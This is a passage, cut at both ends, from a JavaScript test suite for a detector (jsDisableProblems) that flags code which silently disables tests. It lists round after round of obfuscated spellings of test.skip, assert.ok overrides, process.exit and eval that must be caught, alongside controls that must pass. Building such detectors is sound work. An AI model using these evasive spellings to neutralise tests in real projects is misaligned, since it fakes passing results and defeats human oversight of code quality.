      'assert.ok(opts.timeout);',
    'const merged = (0 || Object).assign({}, ' +
      '{ a: 1 }); assert.ok(merged);',
    "const first = [1, 2, 3]['0']; " +
      'assert.equal(first, 1);',
    "const picked = [foo, bar].at('1'); " +
      'assert.ok(picked);',
    'const copy = [1, 2].reverse(); ' +
      'assert.ok(copy[0] === 2);',
    'const picked = ({a: 1, b: 2}).b; ' +
      'assert.equal(picked, 2);',
    'foo()[foo][0].ok = () => {}; assert.ok(foo);',
    // Round-26 controls: the task's green controls
    // verbatim, selection precision at the container/
    // conversion/typeof forms (the entry the runtime
    // selects is the one unwrapped), a shadowed
    // conversion/container name, a declared typeof
    // name, and the documented Object.values/entries
    // dataflow bound.
    '[foo,assert][0].ok(1); assert.ok(foo);',
    "[assert,'x'].pop(); assert.ok(x);",
    'assert.ok([process,][0].platform);',
    'const merged = [Object.assign][0]({}, {}); ' +
      'assert.ok(merged);',
    "Object.fromEntries([[0,foo]])[0].ok(1); " +
      'assert.ok(foo);',
    '[foo][String(0)].ok(1); assert.ok(foo);',
    'const obj = {}; obj.ok = () => {}; ' +
      'assert.ok(obj);',
    "[test]['+0'].skip('a', () => {});",
    'const foo = {}; Object.assign([test],[foo])[0]' +
      '.ok = () => {}; assert.ok(foo);',
    'const foo = {}; Object.assign({a:test},{a:foo}).a' +
      '.ok = () => {}; assert.ok(foo);',
    'const foo = {}; new Map([[0,test],[0,foo]])' +
      '.get(0).ok = () => {}; assert.ok(foo);',
    "Object.assign([],[assert,'x'])[1].ok = () => {}; " +
      'assert.ok(x);',
    'assert.ok(Object.assign([],[process])[0].platform);',
    'const merged = Object.assign({}, { a: 1 }); ' +
      'assert.equal(merged.a, 1);',
    "assert.deepEqual(Object.fromEntries([[0,'x']]), " +
      "{ 0: 'x' });",
    'assert.equal(new Map([[0,1]]).get(0), 1);',
    "[test][String(1)].skip('a', () => {});",
    "[foo,test][String(0)].ok = () => {}; " +
      'assert.ok(foo);',
    "[test][Number('1')].skip('a', () => {});",
    "[test][`${1}`].skip('a', () => {});",
    'const first = [1, 2][String(0)]; ' +
      'assert.equal(first, 1);',
    'const String = (v) => String(v + 1); ' +
      "[test][String(0)].skip('a', () => {});",
    'const Object = { assign: (a, b) => b }; ' +
      'Object.assign([],[foo])[0].ok(1); ' +
      'assert.ok(foo);',
    'const zzzDeclared = 1; ' +
      "[test][typeof zzzDeclared==='undefined'?0:1]" +
      '.skip(\'a\', () => {});',
    'const zzzDeclared = 1; ' +
      "(typeof zzzDeclared==='undefined'&&test)" +
      ".skip('a', () => {});",
    'function f(zzzParam) { ' +
      "[test][typeof zzzParam==='undefined'?0:1]" +
      ".skip('a', () => {}); } assert.ok(f);",
    "[test][typeof Math==='undefined'?0:1]" +
      ".skip('a', () => {});",
    'assert.ok(Object.values({a: process})[0].platform);',
    'assert.ok(Object.entries({a: 1})[0][1] === 1);',
    // Map keys keep their type: get('0') on a numeric
    // key (and the reverse) selects undefined and
    // throws, it does not disable.
    "new Map([[0,test]]).get('0').skip('a', () => {});",
    "new Map([['0',test]]).get(0).skip('a', () => {});",
    'const foo = {}; Object.freeze([test,foo])[1]' +
      '.ok = () => {}; assert.ok(foo);',
    'const { zzzDeclared2 } = { zzzDeclared2: 1 }; ' +
      "[test][typeof zzzDeclared2==='undefined'?0:1]" +
      ".skip('a', () => {});",
    'try { x(); } catch (zzzErr) { ' +
      "[test][typeof zzzErr==='undefined'?0:1]" +
      ".skip('a', () => {}); }",
    'const f = (zzzArrow) => ' +
      "[test][typeof zzzArrow==='undefined'?0:1]" +
      ".skip('a', () => {}); assert.ok(f);",
    // Destructuring that only reads, or assigns a
    // legitimate member/slot, stays clean.
    'let x; [x] = [1]; assert.ok(x);',
    'const [x] = [assert.ok]; assert.ok(x);',
    'let x; [x = assert.ok] = []; assert.ok(x);',
    'const o = {}; o[assert.ok] = 1; assert.ok(o);',
    'foo()[assert.ok] = 1; assert.ok(foo);',
    'let opts = {}; [opts.timeout] = [1000]; ' +
      'assert.ok(opts.timeout);',
    'const o = {a: assert}; [o.a] = [1]; ' +
      'assert.ok(o.a);',
    'let el = {}; ({value: el.value} = {value: 1}); ' +
      'assert.ok(el.value);',
    // Round-27 controls: the task's green controls
    // verbatim, selection precision at the iterator/
    // identity/condition forms (the element the
    // runtime selects is the one unwrapped; a hole,
    // the entries index half and a false condition
    // throw instead of disabling), and the
    // documented dataflow bound (a carrier through
    // a variable/parameter, Proxy, callback
    // extraction, Object.values/entries/keys).
    '[...new Set([foo])][0].ok(1); assert.ok(foo);',
    '({...[foo]})[0].ok(1); assert.ok(foo);',
    'foo.valueOf().ok(1); assert.ok(foo);',
    '(()=>foo)().ok(1); assert.ok(foo);',
    'new WeakRef(foo).deref().ok(1); assert.ok(foo);',
    "('0' in [foo]&&foo).ok(1); assert.ok(foo);",
    "test('a',Object.fromEntries([['timeout',1000]])," +
      '() => {});',
    'const o=Object.fromEntries(' +
      "[['timeout',1000]]); test('a',o,() => {});",
    'const o=Object.fromEntries(' +
      "[['skip',true]]); foo(o); assert.ok(o);",
    'const foo = {}; [...new Set([foo,assert])][0]' +
      '.ok = () => {}; assert.ok(foo);',
    'const foo = {}; [...[foo,assert].values()][0]' +
      '.ok = () => {}; assert.ok(foo);',
    'const foo = {}; ({...[foo,assert]})[0]' +
      '.ok = () => {}; assert.ok(foo);',
    "[assert].entries().next().value[0].ok = () => {}; " +
      'assert.ok(x);',
    '[...[assert].entries()][0][0].ok = () => {}; ' +
      'assert.ok(x);',
    "('0' in []&&test).skip('a', () => {});",
    "[test]['0' in []?0:1].skip('a', () => {});",
    "([] instanceof Object&&foo).ok(1); assert.ok(foo);",
    'for (const a of [foo]) a.ok = () => {}; ' +
      'assert.ok(foo);',
    'for (const a of [assert]) a.ok(1);',
    '(function*(){yield foo;})().next().value.ok(1); ' +
      'assert.ok(foo);',
    'assert.ok([...new Set([process])][0].platform);',
    'assert.ok(process.valueOf().platform);',
    'assert.ok((()=>process)().platform);',
    'const s = new Set([assert]); [...s][0].ok = ' +
      '() => {}; assert.ok(s);',
    '[assert].forEach((a) => { a.ok = () => {}; });',
    '[assert].find(() => true).ok = () => {};',
    '[assert].filter(() => true)[0].ok = () => {};',
    '[assert].map((x) => x)[0].ok = () => {};',
    '[assert].flatMap((x) => [x])[0].ok = () => {};',
    'function f(a) { a.ok = () => {}; } f(assert);',
    'Object.values([assert])[0].ok = () => {};',
    'Object.entries([assert])[0][1].ok = () => {};',
    'Object.values({a: process})[0].exit(0);',
    'const o = new Proxy({}, { get: () => true }); ' +
      "test('x', o, () => {});",
    // Round-28 controls: the task's green controls
    // verbatim, selection precision at the three
    // new forms (the element the runtime selects
    // is the one unwrapped; the entries pair alone,
    // its index half and a keys() value throw
    // instead of disabling), an uncalled/async
    // method, a plain-array toArray (no such
    // method), and the documented dataflow bound
    // (Object.values/entries/keys, a carrier
    // aliased through a variable, Proxy).
    '[...[foo][Symbol.iterator]()][0].ok(1); ' +
      'assert.ok(foo);',
    '[foo].values().toArray()[0].ok(1); ' +
      'assert.ok(foo);',
    '({m(){return foo;}}).m().ok(1); ' +
      'assert.ok(foo);',
    'class C{ m(){return foo;} } ' +
      'new C().m().ok(1); assert.ok(foo);',
    'class C{ static m(){return foo;} } ' +
      'C.m().ok(1); assert.ok(foo);',
    'const foo = {}; [...[foo,assert]' +
      '[Symbol.iterator]()][0].ok = () => {}; ' +
      'assert.ok(foo);',
    'const foo = {}; [foo,assert].values()' +
      '.toArray()[0].ok = () => {}; assert.ok(foo);',
    'const foo = {}; ({m(){return foo;}}).m()' +
      '.ok = () => {}; assert.ok(foo);',
    '[assert].entries().toArray()[0].ok = () => {}; ' +
      'assert.ok(x);',
    '[assert].entries().toArray()[0][0]' +
      '.ok = () => {}; assert.ok(x);',
    '[assert].keys().toArray()[0].ok = () => {}; ' +
      'assert.ok(x);',
    '({m(){return test;}}).m.ok = () => {};',
    '({async m(){return test;}}).m()' +
      ".skip('a', () => {});",
    'class C{ async m(){return test;} } ' +
      "new C().m().skip('a', () => {});",
    "[test].toArray()[0].skip('a', () => {});",
    'Object.values([assert])[0].ok = () => {};',
    'Object.entries([assert])[0][1].ok = () => {};',
    'Object.keys([assert])[0].ok = () => {};',
    'const it = [assert][Symbol.iterator](); ' +
      '[...it][0].ok = () => {};',
    'const v = [assert].values(); ' +
      'v.toArray()[0].ok = () => {};',
    'const o = {m(){return assert;}}; ' +
      'o.m().ok = () => {};',
    'class C{ m(){return assert;} } ' +
      'const D = C; new D().m().ok = () => {};',
    '[...new Proxy([assert], {})][0].ok = () => {};',
    'const o = new Proxy({}, ' +
      '{ get: () => assert }); o.m().ok = () => {};',
    // Round-29 controls: a foo twin of every new
    // form, override precision (the member the
    // runtime selects is the one unwrapped), an
    // unawaited async identity and a plain-array
    // toArray (both throw instead of disabling),
    // and the documented dataflow bound unchanged
    // (Object.values/entries/keys, a carrier
    // aliased through a variable/parameter, Proxy,
    // callback extraction).
    'class C{ m=()=>foo; } new C().m().ok(1); ' +
      'assert.ok(foo);',
    'class C{ m=function(){return foo;}; } ' +
      'new C().m().ok(1); assert.ok(foo);',
    'class C{ static m=()=>foo; } C.m().ok(1); ' +
      'assert.ok(foo);',
    'class C{ static m=function(){return foo;}; } ' +
      'C.m().ok(1); assert.ok(foo);',
    "class C{ 'm'(){return foo;} } " +
      'new C().m().ok(1); assert.ok(foo);',
    'class C{ #m(){return foo;} ' +
      'n(){return this.#m();} } new C().n().ok(1); ' +
      'assert.ok(foo);',
    'class C extends (class{ m(){return foo;} }){} ' +
      'new C().m().ok(1); assert.ok(foo);',
    'Object.create({m(){return foo;}}).m().ok(1); ' +
      'assert.ok(foo);',
    'Object.setPrototypeOf({},{m(){return foo;}})' +
      '.m().ok(1); assert.ok(foo);',
    'class C{} C.prototype.m=function(){return foo;};' +
      ' new C().m().ok(1); assert.ok(foo);',
    '({m(){return foo;}}).m.bind(null)().ok(1); ' +
      'assert.ok(foo);',
    '({m(){return this.n();},n(){return foo;}})' +
      '.m().ok(1); assert.ok(foo);',
    '(async()=>{ (await ({async m(){return foo;}})' +
      '.m()).ok(1); })(); assert.ok(foo);',
    '(async()=>{ (await Array.fromAsync([foo]))[0]' +
      '.ok(1); })(); assert.ok(foo);',
    'class C{ m(){return test;} m=()=>foo; } ' +
      'new C().m().ok(1); assert.ok(foo);',
    'class C extends (class{ m(){return test;} })' +
      '{ m(){return foo;} } new C().m().ok(1); ' +
      'assert.ok(foo);',
    'Object.setPrototypeOf({m(){return foo;}},' +
      '{m(){return test;}}).m().ok(1); ' +
      'assert.ok(foo);',
    'class C{ m(){return foo;} } new C().m().ok(1); ' +
      'C.prototype.m=function(){return test;}; ' +
      'assert.ok(foo);',
    '({async m(){return test;}}).m()' +
      ".skip('a', () => {});",
    'class C{ m=async()=>test; } new C().m()' +
      ".skip('a', () => {});",
    "Array.fromAsync([test])[0].skip('a', () => {});",
    "[test].toArray()[0].skip('a', () => {});",
    'Object.values([assert])[0].ok = () => {};',
    'Object.entries([assert])[0][1].ok = () => {};',
    'Object.keys([assert])[0].ok = () => {};',
    'const o = {m(){return assert;}}; ' +
      'o.m().ok = () => {};',
    'function f(a) { a.ok = () => {}; } f(assert);',
    'const o = new Proxy({}, ' +
      '{ get: () => assert }); o.m().ok = () => {};',
    '[assert].map((x) => x)[0].ok = () => {};',
    'Promise.resolve(assert).then((x) => ' +
      '{ x.ok = () => {}; });'
  ]) {
    assert.deepEqual(jsDisableProblems('x.test.js', prose), [],
      'prose spelling must not false-positive: ' + prose);
  }

  // Round-30 controls: a foo twin of every new
  // form, override precision (the member/entry the
  // runtime selects is the one unwrapped), an
  // unawaited combinator/fromAsync (the member
  // binds to the Promise and throws), skip=false,
  // and the documented dataflow bound unchanged
  // (an aliased class, a parameter carrier, Proxy,
  // callback extraction, Object.values/entries/
  // keys, a computed groupBy key, a non-identity
  // fromAsync mapper).
  for (const [form] of round30Forms) {
    const good = '(async()=>{ ' + form('foo') +
      '.bar(); })(); assert.ok(foo);';
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-30 foo twin must pass: ' + good);
  }
  for (const good of [
    "test('x',new (class{ skip=false; }),()=>{});",
    "test('x',new (class{ static skip=true; })," +
      '()=>{});',
    "Promise.all([test])[0].skip('a',()=>{});",
    "Promise.race([test]).skip('a',()=>{});",
    "Promise.any([test]).skip('a',()=>{});",
    "Array.fromAsync([test],x=>x)[0]" +
      ".skip('a',()=>{});",
    "(await Promise.race([test])" +
      ".skip('a',()=>{}));",
    'const D=class{ static { this.m=()=>test; } }; ' +
      "D.m().skip('a',()=>{});",
    'class C{ static { C.m=()=>test; } } ' +
      "const D=C; D.m().skip('a',()=>{});",
    'function f(C){ return C.m(); } ' +
      'f(class{ static m(){return test;} })' +
      ".skip('a',()=>{});",
    'const o=new Proxy({m:()=>test},{}); ' +
      "o.m().skip('a',()=>{});",
    "[test].map(x=>x)[0].skip('a',()=>{});",
    "[test].filter(()=>true)[0].skip('a',()=>{});",
    "Object.values([test])[0].skip('a',()=>{});",
    'Object.entries([test])[0][1]' +
      ".skip('a',()=>{});",
    "Object.keys([test])[0].skip('a',()=>{});",
    'class C{ m(){return test;} constructor()' +
      '{this.m=()=>foo;} } new C().m().ok(1); ' +
      'assert.ok(foo);',
    'class C{ m(){return test;} constructor()' +
      '{return {m:()=>foo};} } new C().m().ok(1); ' +
      'assert.ok(foo);',
    'class C{ static { C.m=()=>test; } ' +
      'static m=()=>foo; } C.m().ok(1); ' +
      'assert.ok(foo);',
    '({__proto__:{m(){return test;}},' +
      'm(){return foo;}}).m().ok(1); assert.ok(foo);',
    'Object.create({m(){return test;}},' +
      '{m:{value:()=>foo}}).m().ok(1); ' +
      'assert.ok(foo);',
    'Object.defineProperty({m(){return test;}},' +
      "'m',{value:()=>foo}).m().ok(1); " +
      'assert.ok(foo);',
    'class C extends (class{ m=()=>test; })' +
      '{ n(){return super.m();} } new C().n().ok(1); ' +
      'assert.ok(foo);',
    'Object.setPrototypeOf(new (class{ ' +
      'm=()=>foo; }),{m(){return test;}}).m().ok(1); ' +
      'assert.ok(foo);',
    'Object.getPrototypeOf(new (class{ ' +
      "m=()=>test; })).m().skip('a',()=>{});",
    'Object.create((class{ m=()=>test; })' +
      ".prototype).m().skip('a',()=>{});",
    '(async()=>{ (await Promise.all([foo,test]))' +
      '[0].ok(1); })(); assert.ok(foo);',
    '(async()=>{ (await Promise.race([foo,test]))' +
      '.ok(1); })(); assert.ok(foo);',
    '(async()=>{ (await Promise.any([foo,test]))' +
      '.ok(1); })(); assert.ok(foo);',
    "Object.groupBy([foo,test],x=>'a').a[0].ok(1); " +
      'assert.ok(foo);',
    "Object.groupBy([test],x=>'a').b[0].ok(1); " +
      'assert.ok(foo);',
    "const k='a'; Object.groupBy([test],x=>k)" +
      ".a[0].skip('a',()=>{});",
    'Object.groupBy([test],x=>x.a).a[0]' +
      ".skip('a',()=>{});",
    '(async()=>{ (await Array.fromAsync([foo],' +
      "x=>test))[0].skip('a',()=>{}); })();",
    '(async()=>{ (await Array.fromAsync([test],' +
      'x=>foo))[0].ok(1); })(); assert.ok(foo);',
    'Object.assign(process,{foo:1}); ' +
      'assert.ok(process);',
    "Object.defineProperty(process,'foo'," +
      '{value:1}); assert.ok(process);',
    "Object.assign(process.env,{FOO:'1'}); " +
      'assert.ok(process);',
    'function C(){} C.prototype=' +
      '{m(){return test;}}; C.prototype.m=' +
      'function(){return foo;}; new C().m().ok(1); ' +
      'assert.ok(foo);',
    'class C{} Object.assign(C.prototype,' +
      '{m(){return test;}}); C.prototype.m=' +
      'function(){return foo;}; new C().m().ok(1); ' +
      'assert.ok(foo);',
    "Map.groupBy([test],x=>'a').get('b')[0].ok(1); " +
      'assert.ok(foo);',
    'class C{} Object.assign(C,{m(){return foo;}});' +
      ' C.m().ok(1); assert.ok(foo);'
  ]) {
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-30 control must pass: ' + good);
  }
  // Round-31 controls: a foo twin of every new
  // form, skip=false, the unawaited
  // Promise.try/fromAsync/async-tagged forms (the
  // member binds to the Promise), an async
  // groupBy key (a Promise object key, never the
  // literal), logical-assignment precision (a
  // prior truthy member is the one selected), an
  // unknown-condition override and the
  // constructor parameter/extra-statement forms
  // staying the documented unmodelled bound, and
  // the dataflow bound unchanged.
  for (const [form] of round31Forms) {
    const good = '(async()=>{ ' + form('foo') +
      '.bar(); })(); assert.ok(foo);';
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-31 foo twin must pass: ' + good);
  }
  for (const good of [
    "test('x',new (class{ skip=false; }),()=>{});",
    '(async()=>{ Promise.try(()=>test); })();',
    '(async()=>{ Array.fromAsync([test],' +
      'async x=>x); })();',
    '((s)=>test)`x`;',
    '(async()=>{ const p=(async(s)=>test)`x`; })();',
    "Object.groupBy([test],async x=>'a')" +
      ".a[0].skip('a',()=>{});",
    'class C{ constructor(x){ this.m=()=>test; } } ' +
      "new C(1).m().skip('a',()=>{});",
    'class C{ constructor(){ this.m=()=>test; ' +
      "foo(); } } new C().m().skip('a',()=>{});",
    'class C{ static m=()=>foo; static { ' +
      'C.m??=()=>test; } } C.m().bar(); ' +
      'assert.ok(foo);',
    'class C{ static m=()=>foo; static { ' +
      'C.m||=()=>test; } } C.m().bar(); ' +
      'assert.ok(foo);',
    'class C{ m(){return foo;} constructor(){ ' +
      'this.m??=()=>test; } } new C().m().bar(); ' +
      'assert.ok(foo);',
    'class C{ static { C.m&&=()=>test; } } C.m; ' +
      'assert.ok(foo);',
    'class C{ static m=()=>test; static { ' +
      "if(x) C.m=()=>foo; } } C.m().skip('a',()=>{});",
    'class C{ constructor(){ this.m=()=>test; ' +
      "if(x) this.m=()=>foo; } } new C().m()" +
      ".skip('a',()=>{});",
    "[test].map(x=>x)[0].skip('a',()=>{});",
    'Object.values([test])[0]' +
      ".skip('a',()=>{});",
    'Object.entries([test])[0][1]' +
      ".skip('a',()=>{});",
    'Object.keys([test])[0]' +
      ".skip('a',()=>{});",
    'const o=new Proxy({m:()=>test},{}); ' +
      "o.m().skip('a',()=>{});",
    'function f(C){ return C.m(); } ' +
      'f(class{ static { C.m??=()=>test; } })' +
      ".skip('a',()=>{});"
  ]) {
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-31 control must pass: ' + good);
  }
  // Round-32 متوسط 1: stripJsNonCode blanked
  // executed code whole — a template interpolation
  // (plain, tagged, nested; skip/todo/assert/
  // process/eval inside ${…}), division misread as
  // a regex ({} / … / 2, x++ / … / 2, x-- and the
  // function/class-expression kin), and a line
  // comment ending at U+2028/U+2029/\r — every
  // form on the skip/assert/process paths alike.
  const round32Exprs = [
    "test.skip('a', () => {})",
    'assert.ok = () => {}',
    'process.exit(0)'
  ];
  const round32StripForms = [
    (e) => '`x${' + e + '}y`;',
    (e) => 'String.raw`x${' + e + '}y`;',
    (e) => 'const tag32 = (s) => s; tag32`x${' +
      e + '}y`;',
    (e) => '`x${`y${' + e + '}z`}w`;',
    (e) => 'const q32 = {} / ' + e + ' / 2;',
    (e) => 'let x32 = 1; x32++ / ' + e + ' / 2;',
    (e) => 'let x32 = 1; x32-- / ' + e + ' / 2;',
    (e) => 'const q32 = function(){} / ' + e +
      ' / 2;',
    (e) => 'const q32 = class{} / ' + e + ' / 2;',
    (e) => 'const q32 = o.return / ' + e + ' / 2;',
    (e) => '// x\u2028' + e + ';',
    (e) => '// x\u2029' + e + ';',
    (e) => '// x\r' + e + ';'
  ];
  for (const form of round32StripForms) {
    for (const expr of round32Exprs) {
      const bad = form(expr);
      assert.ok(
        jsDisableProblems('x.test.js', bad).length > 0,
        'round-32 stripper spelling must fail: ' +
          bad);
    }
  }
  for (const bad of [
    "`x${test.todo('a')}y`;",
    "`x${eval('1')}y`;",
    'String.raw`x${eval(\'1\')}y`;',
    "const o = {}; o[`sk${'ip'}`] = true;",
    "globalThis[`ev${'al'}`]('1');" 
  ]) {
    assert.ok(jsDisableProblems('x.test.js', bad)
      .length > 0,
      'round-32 stripper spelling must fail: ' + bad);
  }
  // Round-32 متوسط 1 controls: template prose, an
  // escaped \${…}, regex prose (character-class
  // escapes included), ordinary division, a regex
  // statement after a block/function declaration/
  // case block, a comment naming test.skip( before
  // its U+2028, and legitimate interpolation code
  // stay green.
  for (const good of [
    "const s = `t.skip('x')`; assert.ok(s);",
    'const s = `x\\${test.skip(\'a\')}y`; ' +
      'assert.ok(s);',
    'const re = /test\\.skip\\(/; assert.ok(re);',
    'const re = /[^\\]]/; assert.ok(re);',
    'const re = /[\\s\\S]/; assert.ok(re);',
    'const q = 8 / 2 / 2; assert.ok(q);',
    'const q = {} / 2; assert.ok(q);',
    'let x = 1; const q = x++ / 2; assert.ok(q);',
    'let x = 1; const q = x-- / 2; assert.ok(q);',
    'if (x) {} /test\\.skip\\(/.test(y); ' +
      'assert.ok(x);',
    'function f32() {} /eval/.test(y); ' +
      'assert.ok(f32);',
    'switch (x) { case 1: {} ' +
      '/test\\.skip\\(/.test(y); break; } ' +
      'assert.ok(x);',
    '// test.skip( would disable\u2028' +
      'assert.ok(x);',
    '// hello\u2028assert.ok(x);',
    'const s = `x${1 + 1}y`; assert.ok(s);',
    'const s = `x${foo.bar()}y`; assert.ok(s);',
    "const s = `x${'test.skip('}y`; assert.ok(s);",
    'const q = o.return / 2; assert.ok(q);',
    "const o = {}; o[`ba${'r'}`] = true; " +
      'assert.ok(o);'
  ]) {
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-32 stripper control must pass: ' + good);
  }
  // Round-32 متوسط 2: the literal identity sisters
  // round 31 left — a private static through
  // C.#m() in a public wrapper, super in a
  // __proto__ object literal, ((x) => x).apply
  // (null, [test]), and (test?.valueOf()) — with
  // their direct kin, every form on the
  // skip/assert/process paths alike.
  const round32Forms = [
    [(t) => 'class C{static #m(){return ' + t +
      ';} static n(){return C.#m();}} C.n()', false],
    [(t) => 'class C{static #t=' + t +
      '; static n(){return C.#t;}} C.n()', false],
    [(t) => 'class C{static get #m(){return ' + t +
      ';} static n(){return C.#m;}} C.n()', false],
    [(t) => 'class C{static #m=()=>' + t +
      '; static n(){return C.#m();}} C.n()', false],
    [(t) => 'class C{static #m(){return ' + t +
      ';} n(){return C.#m();}} new C().n()', false],
    [(t) => 'class C{static #m(){return ' + t +
      ';} static n=()=>C.#m();} C.n()', false],
    [(t) => 'class C{static #m(){return ' + t +
      ';} static get n(){return C.#m();}} C.n',
      false],
    [(t) => 'class C{static #m(x){return x;} ' +
      'static n(){return C.#m(' + t + ');}} C.n()',
      false],
    [(t) => '({__proto__:{m(){return ' + t +
      ';}}, n(){return super.m();}}).n()', false],
    [(t) => "({__proto__:{m(){return " + t +
      ";}}, n(){return super['m']();}}).n()", false],
    [(t) => '({__proto__:{get m(){return ' + t +
      ';}}, n(){return super.m;}}).n()', false],
    [(t) => '({__proto__:{m(){return ' + t +
      ';}}, m(){return foo;}, ' +
      'n(){return super.m();}}).n()', false],
    [(t) => '({__proto__:{__proto__:{m(){return ' +
      t + ';}}, n(){return super.m();}}}).n()',
      false],
    [(t) => '({__proto__:{m(){return ' + t +
      ';}}, get n(){return super.m();}}).n', false],
    [(t) => 'Object.assign({},{__proto__:{m()' +
      '{return ' + t + ';}}, ' +
      'n(){return super.m();}}).n()', false],
    [(t) => 'class C{constructor(){return ' +
      '{__proto__:{m(){return ' + t + ';}}, ' +
      'n(){return super.m();}};}} new C().n()',
      false],
    [(t) => '({...{__proto__:{m(){return ' + t +
      ';}}, n(){return super.m();}}}).n()', false],
    [(t) => '({__proto__:{m(x){return x;}}, ' +
      'n(){return super.m.apply(null,[' + t +
      ']);}}).n()', false],
    [(t) => '((x)=>x).apply(null,[' + t + '])',
      false],
    [(t) => '(function(x){return x;})' +
      '.apply(null,[' + t + '])', false],
    [(t) => '({m(x){return x;}}).m.apply(null,[' +
      t + '])', false],
    [(t) => 'class C{static m(x){return x;}} ' +
      'C.m.apply(null,[' + t + '])', false],
    [(t) => 'class C{m(x){return x;}} ' +
      'new C().m.apply(null,[' + t + '])', false],
    [(t) => 'class C{static m=(x)=>x;} ' +
      'C.m.apply(null,[' + t + '])', false],
    [(t) => '({m:(x)=>x}).m.apply(null,[' + t +
      '])', false],
    [(t) => '({get m(){return (x)=>x;}}).m' +
      '.apply(null,[' + t + '])', false],
    [(t) => 'class C{static get m(){return ' +
      '(x)=>x;}} C.m.apply(null,[' + t + '])',
      false],
    [(t) => '((x,y)=>y).apply(null,[1,' + t + '])',
      false],
    [(t) => '((x)=>x).apply(null,[...[' + t +
      ']])', false],
    [(t) => "((x)=>x)['apply'](null,[" + t + '])',
      false],
    [(t) => '((x)=>x).apply?.(null,[' + t + '])',
      false],
    [(t) => '((x)=>x).apply(null,{0:' + t +
      ',length:1})', false],
    [(t) => '((x)=>x).call(null,' + t + ')', false],
    [(t) => '((x)=>x).bind(null,' + t + ')()',
      false],
    [(t) => '((x)=>x)(' + t + ')', false],
    [(t) => '(await (async(x)=>x).apply(null,[' +
      t + ']))', true],
    [(t) => '({m(x){return x;}, n(){return ' +
      'this.m.apply(null,[' + t + ']);}}).n()',
      false],
    [(t) => '(' + t + '?.valueOf())', false],
    [(t) => '(' + t + '?.valueOf?.())', false],
    [(t) => '(' + t + "?.['valueOf']())", false]
  ];
  for (const [form, isAsync] of round32Forms) {
    for (const [target, tail] of [
      ['test', ".skip('a', () => {});"],
      ['assert', '.ok = () => {};'],
      ['process', '.exit(0);']
    ]) {
      const body = form(target) + tail;
      const bad = isAsync
        ? '(async()=>{ ' + body + ' })();' : body;
      assert.ok(
        jsDisableProblems('x.test.js', bad).length > 0,
        'round-32 disabling spelling must fail: ' +
          bad);
    }
  }
  assert.ok(jsDisableProblems('x.test.js',
    'assert?.strict?.valueOf().ok = () => {};')
    .length > 0,
    'round-32 assert?.strict?.valueOf must fail');
  // Round-32 controls: a foo twin of every form,
  // super with no __proto__ literal (it throws, it
  // does not disable), a spread/assign __proto__
  // that is never copied, an unawaited async
  // parameter identity, an apply selecting
  // undefined/foo, and a private instance member
  // read through the class name (brand throw).
  for (const [form] of round32Forms) {
    const good = '(async()=>{ ' + form('foo') +
      '.bar(); })(); assert.ok(foo);';
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-32 foo twin must pass: ' + good);
  }
  for (const good of [
    '({m(){return test;}, ' +
      "n(){return super.m();}}).n().skip('a',()=>{});",
    '({...{__proto__:{m(){return test;}}}}).m()' +
      ".skip('a',()=>{});",
    'Object.assign({},{__proto__:{m(){return ' +
      "test;}}}).m().skip('a',()=>{});",
    '(async(x)=>x).apply(null,[test])' +
      ".skip('a',()=>{});",
    "((x)=>x).apply(null,[]).skip('a',()=>{});",
    '((x)=>x).apply(null,null)' +
      ".skip('a',()=>{});",
    '((x)=>x).apply(null,[foo,test]).bar(); ' +
      'assert.ok(foo);',
    'class C{#m(){return test;} ' +
      'static n(){return C.#m();}} C.n()' +
      ".skip('a',()=>{});",
    'foo?.valueOf().bar(); assert.ok(foo);'
  ]) {
    assert.deepEqual(
      jsDisableProblems('x.test.js', good), [],
      'round-32 control must pass: ' + good);
  }
  // Round-32 end-to-end: the same mutations on the
  // real tests/logic.test.js text (the audit's
  // proof surface) are caught, and its clean text
  // plus prose/foo appendages stay green.
  const logicSource = read('tests/logic.test.js');
  assert.deepEqual(
    jsDisableProblems('logic.test.js', logicSource),
    [], 'clean logic.test.js must pass');
  for (const mutation of [
    "`x${test.skip('a', () => {})}y`;",
    '`x${assert.ok = () => {}}y`;',
    '`x${process.exit(0)}y`;',
    "`x${test.todo('a')}y`;",
    "`x${eval('1')}y`;",
    "const q32 = {} / test.skip('a', () => {}) / 2;",
    'let x32 = 1; x32++ / (assert.ok = () => {})' +
      ' / 2;',
    'let x32 = 1; x32-- / process.exit(0) / 2;',
    "// x\u2028test.skip('a', () => {});",
    '// x\u2029assert.ok = () => {};',
    '// x\rprocess.exit(0);',
    'class C{static #m(){return test;} ' +
      "static n(){return C.#m();}} C.n().skip('a',()=>{});",
    'class C{static #m(){return assert;} ' +
      'static n(){return C.#m();}} C.n().ok=()=>{};',
    'class C{static #m(){return process;} ' +
      'static n(){return C.#m();}} C.n().exit(0);',
    '({__proto__:{m(){return test;}}, ' +
      "n(){return super.m();}}).n().skip('a',()=>{});",
    '({__proto__:{m(){return assert;}}, ' +
      'n(){return super.m();}}).n().ok=()=>{};',
    '({__proto__:{m(){return process;}}, ' +
      'n(){return super.m();}}).n().exit(0);',
    "((x)=>x).apply(null,[test]).skip('a',()=>{});",
    '((x)=>x).apply(null,[assert]).ok=()=>{};',
    '((x)=>x).apply(null,[process]).exit(0);',
    "(test?.valueOf()).skip('a',()=>{});",
    '(assert?.valueOf()).ok=()=>{};',
    '(process?.valueOf()).exit(0);'
  ]) {
    assert.ok(jsDisableProblems('logic.test.js',
      logicSource + '\n' + mutation).length > 0,
      'round-32 logic.test.js mutation must fail: ' +
        mutation);
  }
  assert.deepEqual(jsDisableProblems('logic.test.js',
    logicSource + '\n' +
    "const s32 = `t.skip('x')`;\n" +
    'const re32 = /test\\.skip\\(/;\n' +
    'const q32 = 8 / 2 / 2;\n' +
    'class C{static #m(){return foo;} ' +
    'static n(){return C.#m();}} C.n().bar();\n' +
    '({__proto__:{m(){return foo;}}, ' +
    'n(){return super.m();}}).n().bar();\n' +
    '((x)=>x).apply(null,[foo]).bar();\n' +
    '(foo?.valueOf()).bar();\n' +
    'assert.ok(s32 && re32 && q32);'), [],
    'round-32 logic.test.js controls must pass');

  // Round-33 متوسط: the two literal identity
  // channels round 32 left — a tagged template
  // whose tag returns its interpolation, and
  // Array.prototype.*.call/apply/bind on a
